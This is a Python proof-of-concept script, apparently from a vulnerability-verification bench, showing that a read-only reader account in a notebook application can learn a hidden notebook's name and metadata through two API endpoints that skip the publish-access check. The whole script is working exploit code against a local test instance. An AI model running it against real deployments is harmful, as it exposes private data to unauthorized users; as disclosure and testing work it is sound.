#!/usr/bin/env python3
"""PoC: publish reader learns name/metadata of a notebook hidden from readers via
/api/notebook/getNotebookConf and /api/notebook/getNotebookInfo (no publish-access check),
while lsNotebooks and the fixed getEncryptedNotebookStatus withhold it.
usage: python3 -I proof.py http://127.0.0.1:6808
The reader account and hidden notebook come from the bench setup (setup_site.py); a reader
cannot create notebooks, so the hidden id is read from /tmp/hidden-notebook-id.txt."""
import base64, json, sys, urllib.request, urllib.error

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:6808").rstrip("/")
AUTH = "Basic " + base64.b64encode(b"reader:Local-test-only-0001!").decode()

def call(path, body):
    req = urllib.request.Request(BASE + path, data=json.dumps(body).encode(),
                                 headers={"Content-Type": "application/json", "Authorization": AUTH})
    try:
        with urllib.request.urlopen(req, timeout=30) as r:
            return r.status, json.loads(r.read() or b"null")
    except urllib.error.HTTPError as e:
        try: data = json.loads(e.read() or b"null")
        except Exception: data = None
        return e.code, data

def fail(msg):
    print("FAIL:", msg); sys.exit(1)

try:
    hid = open("/tmp/hidden-notebook-id.txt").read().strip()
except OSError as e:
    fail("hidden notebook id not available: %s" % e)

# Control 1: the reader's notebook listing must not contain the hidden notebook.
st, ls = call("/api/notebook/lsNotebooks", {})
if st != 200 or not ls or ls.get("code") != 0:
    fail("reader cannot sign in / lsNotebooks failed: %s %s" % (st, ls))
visible = {n["id"]: n["name"] for n in ls["data"]["notebooks"]}
print("control: lsNotebooks as reader ->", visible)
if hid in visible:
    fail("hidden notebook is listed; publish-access rule not in effect")
if not visible:
    fail("no published notebook visible; setup incomplete")

# Control 2: the fixed endpoint now refuses the reader.
st, _ = call("/api/notebook/getEncryptedNotebookStatus", {})
print("control: getEncryptedNotebookStatus as reader -> HTTP", st)
if st != 403:
    fail("fixed endpoint not denied (status %s)" % st)

# Gap: getNotebookConf / getNotebookInfo return the hidden notebook's name and metadata.
st, conf = call("/api/notebook/getNotebookConf", {"notebook": hid})
print("gap: getNotebookConf ->", st, json.dumps(conf)[:400])
st2, info = call("/api/notebook/getNotebookInfo", {"notebook": hid})
print("gap: getNotebookInfo ->", st2, json.dumps(info)[:400])

leaked = None
if st == 200 and conf and conf.get("code") == 0 and (conf["data"].get("name") or ""):
    leaked = conf["data"]["name"]
elif st2 == 200 and info and info.get("code") == 0 and info["data"]["boxInfo"].get("name"):
    leaked = info["data"]["boxInfo"]["name"]
if not leaked:
    fail("hidden notebook name not disclosed")
if leaked in visible.values():
    fail("disclosed name equals a visible notebook name; inconclusive")
print("hidden notebook %s name disclosed to reader: %r" % (hid, leaked))
print("PROOF: OK")
sys.exit(0)
